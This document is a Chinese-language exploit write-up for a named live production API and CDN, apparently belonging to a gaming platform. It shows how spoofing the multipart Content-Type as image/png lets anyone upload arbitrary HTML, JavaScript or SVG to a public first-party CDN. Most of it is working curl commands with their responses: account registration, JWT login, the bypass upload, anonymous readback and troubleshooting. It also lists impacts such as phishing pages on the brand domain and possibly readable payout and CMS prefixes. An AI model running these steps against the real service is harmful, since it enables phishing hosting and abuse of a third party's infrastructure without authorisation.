# NN88 POST /storage — mimetype-only 校验绕过，任意 HTML/JS 落到第一方 CDN

## 0. 结论
- 入口：`POST https://nn88-prod-api.88niuniu.club/storage`（需 player JWT）
- 门禁：仅对 multipart part 的 `Content-Type` 做正则 `/(jpg|jpeg|png|pdf|doc|docx)/`
- S3 key：`<user-uuid>/<原始文件名>`（后缀原样保留）
- 对象 Content-Type：服务端按原始文件名后缀做 `mime-types.lookup()` 写入（**不是** part 声明值）
- 桶 ACL：public-read，CDN 前端 `https://cdn-prod.88niuniu.club`
- 效果：任意 HTML/JS/SVG 匿名托管在第一方品牌域；响应带 `Access-Control-Allow-Origin: *`，无 CSP、无 `X-Content-Type-Options: nosniff`、无 `Content-Disposition`

## 1. 前置条件
1. 自建玩家账号：`POST /auth/register` 只要 `email` + `password`，无邮箱验证、无验证码。
2. `POST /auth/login` 携带 `device.key`（32 字节 base64url）换 player JWT。
3. 上传文件 ≤ 5MB；multipart part 的 `Content-Type` 伪造成 `image/png`。
4. 直连（本机有系统代理时 `--noproxy '*'`，必要时 `--http1.1`）。

## 2. 复现

### 2.1 注册（201，空体）
```bash
curl -s --noproxy '*' -X POST https://nn88-prod-api.88niuniu.club/auth/register \
  -H 'Content-Type: application/json' \
  -d '{"email":"<TEST_EMAIL>","password":"<TEST_PASSWORD>"}'
```

### 2.2 登录拿 player JWT（201）
```bash
curl -s --noproxy '*' -X POST https://nn88-prod-api.88niuniu.club/auth/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"<TEST_EMAIL>","password":"<TEST_PASSWORD>",
       "device":{"key":"<32字节base64url随机串>","platform":"web"}}'
# -> {"success":true,"data":{"token":"eyJhbGciOiJIUzI1NiIs...","typ":"player",...}}
```

### 2.3 上传：part 声明 image/png，文件名 .html
```bash
cat > poc.html <<'EOF'
<!doctype html><html><body><h1>marker-html</h1>
<script>document.title="marker-js"</script></body></html>
EOF

curl -s --noproxy '*' -X POST https://nn88-prod-api.88niuniu.club/storage \
  -H "Authorization: Bearer <PLAYER_JWT>" \
  -F 'files=@poc.html;filename=poc.html;type=image/png'
# -> 201 ["https://cdn-prod.88niuniu.club/<user-uuid>/<10位随机短ID>.html"]
```

### 2.4 匿名回读（零 Cookie、零 Authorization）
```bash
curl -s --noproxy '*' -D - "https://cdn-prod.88niuniu.club/<user-uuid>/<shortid>.html"
```
实测回显：
```
HTTP/1.1 200 OK
Content-Type: text/html
Content-Length: 129
Access-Control-Allow-Origin: *
Cache-Control: max-age=31536000
# 无 Content-Disposition / 无 CSP / 无 X-Content-Type-Options
body: <!doctype html><html><body><h1>marker-html</h1><script>document.title="marker-js"</script></body></html>
```
同法 `filename=poc.js` → `application/javascript`；`filename=poc.svg` → `image/svg+xml`。

### 2.5 对照（证明唯一门禁就是 mimetype）
```bash
curl -s --noproxy '*' -X POST https://nn88-prod-api.88niuniu.club/storage \
  -H "Authorization: Bearer <PLAYER_JWT>" \
  -F 'files=@poc.html;filename=poc.html;type=text/html'
# -> 422 {"message":"Validation failed (expected type is /(jpg|jpeg|png|pdf|doc|docx)/)","error":"Unprocessable Entity","statusCode":422}
```

### 2.6 桶枚举面（受限，记录备查）
```bash
curl -s --noproxy '*' "https://cdn-prod.88niuniu.club/?list-type=2&prefix=<user-uuid>/"
# -> 404（Cloudflare Not Found 页），桶根不可匿名列举
```
key 含 10 位随机短 ID，无法枚举他人对象；但同桶 `payouts/`、`cms/`、`avatars/` 前缀在同桶策略下同样匿名可读，属凭证外泄面（需另行确认具体 key）。

## 3. 判据汇总
| 现象 | 结论 |
|---|---|
| POST /storage + `type=image/png` + `filename=*.html` → 201 且有 CDN URL | 校验只看 part mimetype |
| 匿名 GET → 200 `text/html`，body 原样含上传的 `<script>` | 第一方域任意 HTML/JS 托管成立 |
| `ACAO:*`、无 CSP、无 nosniff | 可跨源被任意站点 fetch / 作为脚本源引用 |
| 同文件 `type=text/html` → 422 | 唯一门禁就是 mimetype 正则，与内容无关 |
| `GET /?list-type=2` → 404 | 桶不可列举，只能用自己的上传回显 URL |

## 4. 失败排查
- 422 `Validation failed (expected type is ...)`：part 的 `Content-Type` 没改成白名单值（curl 要用 `;type=image/png`，`-F 'files=@x'` 默认猜成 `text/html` 或 `application/octet-stream`）。
- 401/403：JWT 过期或缺 `Bearer ` 前缀；login 时必须带 `device.key`。
- 5MB 以上被拒。
- 代理环境导致 403/连接中断：`--noproxy '*'`、`--http1.1`。

## 5. 影响与延伸
- 第一方品牌 CDN 域托管钓鱼页 / 品牌滥用（域名可信度高，易绕过邮件与浏览器信誉策略）。
- 为后续利用提供同源脚本源（若后台/CMS 有拼接该域资源的点）。
- 同桶多前缀匿名可读 → 凭证、内部导出文件的外泄面。

## 6. 口径来源
- 线上：`https://nn88-prod-api.88niuniu.club`、`https://cdn-prod.88niuniu.club`
- 离线源码：已解包生产镜像 `/opt/artex/data/tasks/33/.../app/dist/main.js`，BUILD_VERSION `v0.3.1-20261109-e9fc617`，与线上 `/health` 一致。